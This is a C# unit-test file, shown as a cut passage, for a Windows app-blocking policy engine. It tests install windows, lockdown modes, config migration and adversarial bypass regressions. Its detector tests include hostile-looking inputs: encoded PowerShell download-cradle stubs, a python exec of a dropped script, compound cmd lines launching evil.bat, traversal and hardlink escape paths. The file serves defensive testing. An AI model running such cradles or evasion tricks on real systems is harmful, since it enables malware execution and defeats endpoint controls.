            404, "BigSuiteSetup", @"C:\Users\Alice\Downloads\BigSuiteSetup.exe",
            AuthenticodeSigner: "CN=BigSuite Inc.",
            SignatureStatus: SignatureVerificationStatus.Valid,
            MotwZoneId: 3,
            IsInInstallWindow: true);
        Assert.False(ProcessPolicyEvaluator.Evaluate(installerDuringWin, engine.Configuration, T0.AddMinutes(40)).ShouldTerminate);
        Assert.True(ProcessPolicyEvaluator.Evaluate(installerDuringWin with { SignatureStatus = SignatureVerificationStatus.Tampered }, engine.Configuration, T0.AddMinutes(40)).ShouldTerminate);

        // End Install Window early -> immediate tightening!
        Assert.True(engine.EndInstallWindowEarly(T0.AddMinutes(45)).Ended);
        Assert.False(engine.Configuration.AppBlocker.ActiveInstallWindow.IsActive(T0.AddMinutes(45)));

        // Under Commitment Lock: Install Window is COMPLETELY DISABLED (doesn't even queue!).
        Assert.True(engine.LockFocusSession(T0.AddMinutes(46).AddHours(1), T0.AddMinutes(46)).AppliedImmediately);
        var lockedWin = engine.RequestInstallWindow(15, T0.AddMinutes(47));
        Assert.False(lockedWin.AppliedImmediately);
        Assert.Null(lockedWin.QueuedChange);
        Assert.Contains("Commitment Lock", lockedWin.Message);
    }

    [Fact]
    public void Batch2_ScopedInstallerHelpers_LauncherDenylist_AndStrictMicrosoftRedists()
    {
        Assert.True(AppGroupKeyBuilder.IsGeneralPurposeLauncher("powershell", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"));
        Assert.True(AppGroupKeyBuilder.IsGeneralPurposeLauncher("chrome", @"C:\Program Files\Google\Chrome\Application\chrome.exe"));
        Assert.True(AppGroupKeyBuilder.IsGeneralPurposeLauncher("7zFM", @"C:\Program Files\7-Zip\7zFM.exe"));
        Assert.True(AppGroupKeyBuilder.IsGeneralPurposeLauncher("winget", @"C:\Users\Alice\AppData\Local\Microsoft\WindowsApps\winget.exe"));
        Assert.False(AppGroupKeyBuilder.IsGeneralPurposeLauncher("NotionSetup", @"C:\Users\Alice\Downloads\NotionSetup.exe"));

        var vcRedist = new ProcessInspectionInfo(
            501, "vc_redist.x64", @"C:\Temp\vc_redist.x64.exe",
            ProductName: "Microsoft Visual C++ 2015-2022 Redistributable",
            AuthenticodeSigner: "CN=Microsoft Corporation",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.True(AppGroupKeyBuilder.IsAllowedMicrosoftRuntimeRedist(vcRedist));

        var unrelatedMs = vcRedist with { ProcessName = "msedge", ProductName = "Microsoft Edge" };
        Assert.False(AppGroupKeyBuilder.IsAllowedMicrosoftRuntimeRedist(unrelatedMs));
        Assert.False(AppGroupKeyBuilder.IsAllowedMicrosoftRuntimeRedist(vcRedist with { SignatureStatus = SignatureVerificationStatus.Unsigned }));
    }

    [Fact]
    public void Batch3_StrictAutoLearnAutoPromotion_AndBackwardCompatibleV111Migration()
    {
        var engine = new PolicyEngine();
        Assert.True(engine.SetAppProtectionMode(AppProtectionMode.StrictLockdown, T0).AppliedImmediately);
        Assert.True(engine.Configuration.AppBlocker.StrictAutoLearn.IsActive);
        Assert.False(engine.Configuration.AppBlocker.StrictAutoLearn.IsPromotedToFullStrict);

        // Weakening StrictLockdown -> SmartProtection queues behind Critical cooldown!
        var weaken = engine.SetAppProtectionMode(AppProtectionMode.SmartProtection, T0.AddMinutes(5));
        Assert.False(weaken.AppliedImmediately);
        Assert.Equal(PolicyChangeSeverity.Critical, weaken.QueuedChange!.Severity);

        // During Strict Auto-Learn: pre-baseline app runs, post-watermark app is blocked immediately!
        var preBaselineApp = new ProcessInspectionInfo(
            601, "MyOldTool", @"C:\Program Files\MyOldTool\MyOldTool.exe",
            AuthenticodeSigner: "CN=MyOldTool Inc.",
            SignatureStatus: SignatureVerificationStatus.Valid,
            IsPreBaselineVerified: true);
        Assert.False(ProcessPolicyEvaluator.Evaluate(preBaselineApp, engine.Configuration, T0.AddHours(1)).ShouldTerminate);

        var postWatermarkApp = preBaselineApp with { IsPreBaselineVerified = false };
        Assert.True(ProcessPolicyEvaluator.Evaluate(postWatermarkApp, engine.Configuration, T0.AddHours(1)).ShouldTerminate);

        // Does NOT promote before 48h wall-clock OR before 8h active desktop time OR before 6h quiet period OR if Circuit Breaker tripped!
        var (_, promoted47h) = engine.AdvanceStrictAutoLearn(T0.AddHours(47), deltaActiveInteractiveSeconds: 8 * 3600, circuitBreakerHealthy: true);
        Assert.False(promoted47h);

        // Unhealthy circuit breaker blocks promotion even after 48h + 8h + 6h!
        var (_, promotedUnhealthy) = engine.AdvanceStrictAutoLearn(T0.AddHours(50), deltaActiveInteractiveSeconds: 0, circuitBreakerHealthy: false);
        Assert.False(promotedUnhealthy);

        // Healthy circuit breaker + 48h wall-clock + 8h active + 6h quiet -> PROMOTES AUTOMATICALLY!
        var (_, promotedOk) = engine.AdvanceStrictAutoLearn(T0.AddHours(50), deltaActiveInteractiveSeconds: 0, circuitBreakerHealthy: true);
        Assert.True(promotedOk);
        Assert.True(engine.Configuration.AppBlocker.StrictAutoLearn.IsPromotedToFullStrict);
        Assert.False(engine.Configuration.AppBlocker.StrictAutoLearn.IsActive);

        // Once promoted to full Strict Lockdown, unapproved pre-baseline app is NOW BLOCKED!
        Assert.True(ProcessPolicyEvaluator.Evaluate(preBaselineApp, engine.Configuration, T0.AddHours(51)).ShouldTerminate);

        // Backward-compatible v1.1.1 -> v1.2.0 state.json migration:
        // Preserves existing AppTrustRules, strips legacy binary:path:, and infers EffectiveProtectionMode!
        const string v111Json = """
        {
          "configuration": {
            "appBlocker": {
              "newAppGuard": "delayBeforeLaunch",
              "newAppGuardEnforcementMode": "enforce",
              "unsignedGuardMode": "enforce",
              "unsignedScope": "highRiskAndMotwOnly",
              "blockUnsignedOrTamperedApps": true,
              "appTrustRules": [
                {
                  "scope": "installFolder",
                  "value": "C:\\Program Files\\ExistingApp",
                  "displayName": "ExistingApp"
                },
                {
                  "scope": "exactBinaryHash",
                  "value": "path:c:\\tools\\insecure_legacy.exe",
                  "displayName": "LegacyPathRule"
                },
                {
                  "scope": "exactBinaryHash",
                  "value": "abcdef0123456789",
                  "displayName": "ValidHashRule"
                }
              ]
            }
          }
        }
        """;

        var migrated = PolicyEngineJson.DeserializeState(v111Json);
        Assert.Equal(AppProtectionMode.SmartProtection, migrated.Configuration.AppBlocker.EffectiveProtectionMode);
        Assert.Equal(AppProtectionMode.SmartProtection, migrated.Configuration.AppBlocker.ProtectionMode);
        Assert.Equal(2, migrated.Configuration.AppBlocker.AppTrustRules.Count);
        Assert.Contains(migrated.Configuration.AppBlocker.AppTrustRules, r => r.DisplayName == "ExistingApp");
        Assert.Contains(migrated.Configuration.AppBlocker.AppTrustRules, r => r.DisplayName == "ValidHashRule");
        Assert.DoesNotContain(migrated.Configuration.AppBlocker.AppTrustRules, r => r.DisplayName == "LegacyPathRule");

        // Migrated v1.1.1 Smart Protection runs unified Script/LOLBin guard immediately without manual mode re-selection!
        var migratedCradle = new ProcessInspectionInfo(
            610, "powershell", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            AuthenticodeSigner: "CN=Microsoft Windows",
            SignatureStatus: SignatureVerificationStatus.Valid,
            CommandLine: "powershell -enc SQBFAFgA...");
        Assert.True(ProcessPolicyEvaluator.Evaluate(migratedCradle, migrated.Configuration, T0).ShouldTerminate);

        // Migrated v1.1.1 LockCompletely + Enforce preserves full Strict Lockdown (never silently downgrades)!
        const string v111StrictJson = """
        {
          "configuration": {
            "appBlocker": {
              "newAppGuard": "lockCompletely",
              "newAppGuardEnforcementMode": "enforce",
              "unsignedGuardMode": "enforce",
              "blockUnsignedOrTamperedApps": true
            }
          }
        }
        """;
        var migratedStrict = PolicyEngineJson.DeserializeState(v111StrictJson);
        Assert.Equal(AppProtectionMode.StrictLockdown, migratedStrict.Configuration.AppBlocker.ProtectionMode);
        Assert.True(migratedStrict.Configuration.AppBlocker.StrictAutoLearn.IsPromotedToFullStrict);
        Assert.True(ProcessPolicyEvaluator.Evaluate(preBaselineApp, migratedStrict.Configuration, T0).ShouldTerminate);
    }

    [Fact]
    public void AdversarialSecurityRegressions_StoreApps_PathTraversal_Hardlinks_Obfuscation_AndJournalImmutability()
    {
        var strictConfig = new PolicyConfiguration
        {
            BrowserHardening = new BrowserHardeningPolicy
            {
                ManagedBrowsersEnabled = true,
                BlockUnmanagedBrowsers = true,
                AutoDetectHeuristicBrowsers = true,
                AllowedManagedBrowsers = [ManagedBrowserKind.Chrome, ManagedBrowserKind.Edge]
            },
            AppBlocker = new AppBlockerPolicy
            {
                ProtectionMode = AppProtectionMode.SmartProtection,
                DeveloperWorkspaces =
                [
                    new DeveloperWorkspaceEntry
                    {
                        FolderPath = @"C:\dev\myproject",
                        DisplayName = "MyProject",
                        AddedAtUtc = T0
                    }
                ],
                AppTrustRules =
                [
                    new AppTrustRule
                    {
                        Scope = AppTrustScope.InstallFolder,
                        Value = @"C:\Program Files\UnsignedAdminApp",
                        DisplayName = "UnsignedAdminApp",
                        ApprovedWatermarkUsn = 5000,
                        VolumeUsnJournalId = 0xAABBCCDD
                    }
                ]
            }
        };

        // 1. Third-party Microsoft Store app signed by "Microsoft Windows Store Publisher" MUST be quarantined (NOT inbox-exempt)!
        var thirdPartyStoreApp = new ProcessInspectionInfo(
            701, "Telegram", @"C:\Program Files\WindowsApps\TelegramMessengerLLP.TelegramDesktop_5.0_x64__t4vj0pshhgkwm\Telegram.exe",
            PackageFamilyName: "TelegramMessengerLLP.TelegramDesktop_t4vj0pshhgkwm",
            AuthenticodeSigner: "CN=Microsoft Windows Store Publisher",
            SignatureStatus: SignatureVerificationStatus.Valid,
            IsPreBaselineVerified: false);
        Assert.True(ProcessPolicyEvaluator.Evaluate(thirdPartyStoreApp, strictConfig, T0).ShouldTerminate);

        // Genuine Microsoft inbox app signed by "Microsoft Windows Store Publisher" IS allowed!
        var legitStoreInbox = new ProcessInspectionInfo(
            702, "CalculatorApp", @"C:\Program Files\WindowsApps\Microsoft.WindowsCalculator_11.0_arm64__8wekyb3d8bbwe\CalculatorApp.exe",
            PackageFamilyName: "Microsoft.WindowsCalculator_8wekyb3d8bbwe",
            AuthenticodeSigner: "CN=Microsoft Windows Store Publisher",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.False(ProcessPolicyEvaluator.Evaluate(legitStoreInbox, strictConfig, T0).ShouldTerminate);

        // "Microsoft Windows Store Publisher" MUST NOT grant %SystemRoot% or Edge browser privileges!
        Assert.False(ProcessPolicyEvaluator.IsMicrosoftSigner("CN=Microsoft Windows Store Publisher"));
        var storeSignedSys32 = new ProcessInspectionInfo(
            703, "svchost", @"C:\Windows\System32\svchost.exe",
            AuthenticodeSigner: "CN=Microsoft Windows Store Publisher",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.True(ProcessPolicyEvaluator.Evaluate(storeSignedSys32, strictConfig, T0).ShouldTerminate);

        // 2. Browser & OneDrive AppData path spoofing on non-OS drive / arbitrary folder MUST be blocked!
        var spoofedChromePath = new ProcessInspectionInfo(
            704, "chrome", @"D:\Fake\AppData\Local\Google\Chrome\chrome.exe",
            AuthenticodeSigner: "CN=Google LLC",
            SignatureStatus: SignatureVerificationStatus.Valid,
            HasEmbeddedBrowserEngine: true);
        Assert.True(ProcessPolicyEvaluator.Evaluate(spoofedChromePath, strictConfig, T0).ShouldTerminate);

        var spoofedOneDrivePath = new ProcessInspectionInfo(
            705, "OneDrive", @"C:\Evil\AppData\Local\Microsoft\OneDrive\OneDrive.exe",
            AuthenticodeSigner: "CN=Microsoft Corporation",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.True(ProcessPolicyEvaluator.Evaluate(spoofedOneDrivePath, strictConfig, T0).ShouldTerminate);

        // 3. ApprovedWatermarkUsn (without SignerPin) fails closed on signed post-approval drops, null FileUsn, and null JournalId!
        var postApprovalSignedDrop = new ProcessInspectionInfo(
            706, "thirdparty", @"C:\Program Files\UnsignedAdminApp\thirdparty.exe",
            AuthenticodeSigner: "CN=Random Vendor LLC",
            SignatureStatus: SignatureVerificationStatus.Valid,
            FileUsn: 9999,
            VolumeUsnJournalId: 0xAABBCCDD);
        Assert.True(ProcessPolicyEvaluator.Evaluate(postApprovalSignedDrop, strictConfig, T0).ShouldTerminate);

        var nullUsnDrop = postApprovalSignedDrop with { FileUsn = null };
        Assert.True(ProcessPolicyEvaluator.Evaluate(nullUsnDrop, strictConfig, T0).ShouldTerminate);

        var nullJournalDrop = postApprovalSignedDrop with { FileUsn = 4000, VolumeUsnJournalId = null };
        Assert.True(ProcessPolicyEvaluator.Evaluate(nullJournalDrop, strictConfig, T0).ShouldTerminate);

        // 4. Developer Workspace & InstallFolder reject path traversal (..), and hardlink escapes from Downloads are blocked!
        Assert.False(AppGroupKeyBuilder.IsSafeDeveloperWorkspacePath(@"C:\dev\.."));
        Assert.False(AppGroupKeyBuilder.IsSafeDeveloperWorkspacePath(@"C:\dev\proj\..\.."));
        Assert.False(AppGroupKeyBuilder.IsSafeDeveloperWorkspacePath(@"C:\dev\*"));
        Assert.False(AppGroupKeyBuilder.IsSafeInstallFolderRuleValue(@"C:\Program Files\SomeApp\.."));
        Assert.False(ScriptAndLolBinInspector.IsPathInsideDeveloperWorkspaces(
            @"C:\dev\myproject\..\Users\Alice\Evil\drop.ps1",
            strictConfig.AppBlocker.DeveloperWorkspaces));

        var hardlinkIntoDevWs = new ProcessInspectionInfo(
            707, "tool", @"C:\dev\myproject\bin\tool.exe",
            SignatureStatus: SignatureVerificationStatus.Unsigned,
            HardlinkPaths: [@"C:\dev\myproject\bin\tool.exe", @"C:\Users\Alice\Downloads\evil.exe"]);
        Assert.True(ProcessPolicyEvaluator.Evaluate(hardlinkIntoDevWs, strictConfig, T0).ShouldTerminate);

        // 5. SafeSelfUpdate Channel 5 rejects non-OS drive or untrusted signer DriverStore; Channel 4 rejects MOTW/Downloads; Channel 2 checks hardlinks!
        var fakeDriveDriverStore = new ProcessInspectionInfo(
            708, "evil", @"D:\Windows\System32\DriverStore\FileRepository\evil\evil.exe",
            AuthenticodeSigner: "CN=Random Corp",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.Equal(SafeSelfUpdateChannel.None, SafeSelfUpdateEvaluator.Evaluate(fakeDriveDriverStore, strictConfig));

        var untrustedOsDriverStore = fakeDriveDriverStore with { ExecutablePath = @"C:\Windows\System32\DriverStore\FileRepository\evil\evil.exe" };
        Assert.Equal(SafeSelfUpdateChannel.None, SafeSelfUpdateEvaluator.Evaluate(untrustedOsDriverStore, strictConfig));

        var legitOemDriverStore = untrustedOsDriverStore with { AuthenticodeSigner = "CN=NVIDIA Corporation" };
        Assert.Equal(SafeSelfUpdateChannel.WindowsUpdateOrDriverStore, SafeSelfUpdateEvaluator.Evaluate(legitOemDriverStore, strictConfig));

        var motwTempUpdater = new ProcessInspectionInfo(
            709, "Updater", @"C:\Users\Alice\Downloads\DiscordUpdate.exe",
            AuthenticodeSigner: "CN=Discord Inc.",
            ProductName: "Discord",
            SignatureStatus: SignatureVerificationStatus.Valid,
            MotwZoneId: 3,
            ParentExecutablePath: @"C:\Users\Alice\AppData\Local\Discord\app-1.0\Discord.exe",
            ParentSignerCn: "Discord Inc.",
            ParentProductName: "Discord",
            ParentIsTrustedSignedApp: true);
        Assert.Equal(SafeSelfUpdateChannel.None, SafeSelfUpdateEvaluator.Evaluate(motwTempUpdater, strictConfig));

        var knownBaseline = new KnownSignedAppSnapshot(
            PreBaselineMsixPfns: new HashSet<string>(StringComparer.OrdinalIgnoreCase),
            PreBaselineFolderSignerCns: new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase)
            {
                [@"C:\Users\Alice\AppData\Local\Discord"] = "Discord Inc."
            },
            PreBaselineSignerAndProductKeys: new HashSet<string>(StringComparer.OrdinalIgnoreCase));
        var hardlinkedUpdate = new ProcessInspectionInfo(
            710, "Discord", @"C:\Users\Alice\AppData\Local\Discord\app-1.0.99\Discord.exe",
            AuthenticodeSigner: "CN=Discord Inc.",
            SignatureStatus: SignatureVerificationStatus.Valid,
            HardlinkPaths: [@"C:\Users\Alice\AppData\Local\Discord\app-1.0.99\Discord.exe", @"C:\Users\Alice\Downloads\evil.exe"]);
        Assert.Equal(SafeSelfUpdateChannel.None, SafeSelfUpdateEvaluator.Evaluate(hardlinkedUpdate, strictConfig, knownBaseline));

        // 6. IsAllowedMicrosoftRuntimeRedist NEVER trusts mutable ProcessName!
        var renamedPowershell = new ProcessInspectionInfo(
            711, "vc_redist", @"C:\Temp\vc_redist.exe",
            ProductName: "Microsoft Windows Operating System",
            FileDescription: "Windows PowerShell",
            OriginalFileName: "PowerShell.EXE",
            AuthenticodeSigner: "CN=Microsoft Corporation",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.False(AppGroupKeyBuilder.IsAllowedMicrosoftRuntimeRedist(renamedPowershell));

        // 7. ScriptAndLolBinInspector obfuscated flags, compound commands, and traversal canonicalization!
        Assert.NotNull(ScriptAndLolBinInspector.DetectMaliciousCradle("powershell", null, "powershell -encoded SQBFAFgA..."));
        Assert.NotNull(ScriptAndLolBinInspector.DetectMaliciousCradle("powershell", null, "powershell /enc SQBFAFgA..."));
        Assert.NotNull(ScriptAndLolBinInspector.DetectMaliciousCradle("powershell", null, "powershell -e \"SQBFAFgAIABoAGUAbABsAG8A\""));
        Assert.NotNull(ScriptAndLolBinInspector.DetectMaliciousCradle("python", null, "python -c \"exec( open('drop.py').read() )\""));

        var psQuotedCompound = ScriptAndLolBinInspector.ExtractReferencedPayloadPaths(
            "powershell", null, "powershell.exe -Command \"& '.\\evil.ps1'\"", @"C:\Users\Alice\Downloads");
        Assert.Contains(@"C:\Users\Alice\Downloads\evil.ps1", psQuotedCompound, StringComparer.OrdinalIgnoreCase);

        var cmdAttached = ScriptAndLolBinInspector.ExtractReferencedPayloadPaths(
            "cmd", null, @"cmd.exe /cC:\Users\Alice\Downloads\evil.bat", @"C:\Windows\System32");
        Assert.Contains(@"C:\Users\Alice\Downloads\evil.bat", cmdAttached, StringComparer.OrdinalIgnoreCase);

        var cmdCompound = ScriptAndLolBinInspector.ExtractReferencedPayloadPaths(
            "cmd", null, "cmd.exe /c \"cd /d C:\\foo && evil.bat\"", @"C:\Users\Alice\Downloads");
        Assert.Contains(@"C:\Users\Alice\Downloads\evil.bat", cmdCompound, StringComparer.OrdinalIgnoreCase);

        var psTraversal = ScriptAndLolBinInspector.ExtractReferencedPayloadPaths(
            "powershell", null, @"powershell.exe -File C:\dev\myproject\..\..\Users\Alice\Evil\drop.ps1", @"C:\dev\myproject");
        Assert.Contains(@"C:\Users\Alice\Evil\drop.ps1", psTraversal, StringComparer.OrdinalIgnoreCase);

        // 8. RecordVolumeWatermarks NEVER advances watermark on USN journal reset, and LockFocusSession clears active Install Window!
        var engine = new PolicyEngine
        {
            Cooldown = new CooldownSettings { StandardDelay = TimeSpan.Zero, CriticalMinimumDelay = TimeSpan.Zero }
        };
        Assert.True(engine.RecordVolumeWatermarks(
            [new VolumeUsnWatermark { DriveLetter = "C", VolumeSerial = 0x11223344, UsnJournalId = 0xAAA, WatermarkUsn = 1000, CapturedAtUtc = T0 }],
            T0));
        // Same VolumeSerial with different UsnJournalId (journal reset!) MUST NOT overwrite WatermarkUsn!
        Assert.False(engine.RecordVolumeWatermarks(
            [new VolumeUsnWatermark { DriveLetter = "C", VolumeSerial = 0x11223344, UsnJournalId = 0xBBB, WatermarkUsn = 99999, CapturedAtUtc = T0.AddHours(1) }],
            T0.AddHours(1)));
        Assert.Equal(1000L, Assert.Single(engine.Configuration.AppBlocker.VolumeWatermarks).WatermarkUsn);

        Assert.True(engine.SetAppProtectionMode(AppProtectionMode.SmartProtection, T0).AppliedImmediately);
        Assert.True(engine.RequestInstallWindow(30, T0).AppliedImmediately);
        Assert.True(engine.Configuration.AppBlocker.ActiveInstallWindow.IsActive(T0.AddMinutes(1)));
        Assert.True(engine.LockFocusSession(T0.AddHours(2), T0.AddMinutes(2)).AppliedImmediately);
        Assert.False(engine.Configuration.AppBlocker.ActiveInstallWindow.IsActive(T0.AddMinutes(3)));
    }
}
